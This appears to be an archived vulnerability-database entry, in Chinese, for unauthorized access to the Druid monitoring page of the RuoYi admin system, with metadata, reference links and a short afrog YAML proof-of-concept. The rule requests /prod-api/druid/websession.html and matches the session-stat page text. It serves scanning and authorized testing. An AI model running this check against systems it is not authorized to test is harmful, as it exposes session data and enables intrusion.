---
title: 'ruoyi-druid-unauth: 若依管理系统未授权访问'
cve: ''
severity: 高危
type: ''
vendor: apache
product: ruoyi-druid-unauth
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/ruoyi-druid-unauth.yaml
biupoc_url: https://poc.biu.life/ti/XVKTvlUe4RhBiEtakXNRhZDKhwXAGGAq-YhLY1_6hO3tvIKJ2aHJA2PZ0JSU9mOTa0HNmmD3o41DYal7hYUB-IxJ8WlwK3X9csTOEh0pcQo
references:
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E6%96%87%E5%BA%93%E3%80%91peiqi%E6%96%87%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-Druid%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://blog.csdn.net/qq_43936524/article/details/113820815
- https://www.cnblogs.com/xyz315/p/15209340.html
- https://cn-sec.com/archives/342994.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://bbs.huaweicloud.com/blogs/403464
- https://comate.baidu.com/zh/page/8tvb3692bec
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-69484
- https://github.com/SleepingBag945/dddd/releases
---

# ruoyi-druid-unauth: 若依管理系统未授权访问

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XVKTvlUe4RhBiEtakXNRhZDKhwXAGGAq-YhLY1_6hO3tvIKJ2aHJA2PZ0JSU9mOTa0HNmmD3o41DYal7hYUB-IxJ8WlwK3X9csTOEh0pcQo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ruoyi-druid-unauth
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

若依管理系统未授权访问

## PoC

```yaml
id: ruoyi-druid-unauth

info:
  name: 若依管理系统未授权访问
  author: Str1am
  severity: high
  verified: true
  description: |-
    若依管理系统未授权访问
  tags: ruoyi,druid,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /prod-api/druid/websession.html
    expression: response.status == 200 && response.body.bcontains(b'Druid Web Session Stat') && response.body.bcontains(b'Web Session Stat')
expression: r0()
```

独立文件：[`pocs/2025/2025_ruoyi-druid-unauth-若依管理系统未授权访问.yaml`](../../pocs/2025/2025_ruoyi-druid-unauth-若依管理系统未授权访问.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/ruoyi-druid-unauth.yaml
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E6%96%87%E5%BA%93%E3%80%91peiqi%E6%96%87%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-Druid%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://blog.csdn.net/qq_43936524/article/details/113820815
- https://www.cnblogs.com/xyz315/p/15209340.html
- https://cn-sec.com/archives/342994.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://bbs.huaweicloud.com/blogs/403464
- https://comate.baidu.com/zh/page/8tvb3692bec
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-69484
- https://github.com/SleepingBag945/dddd/releases
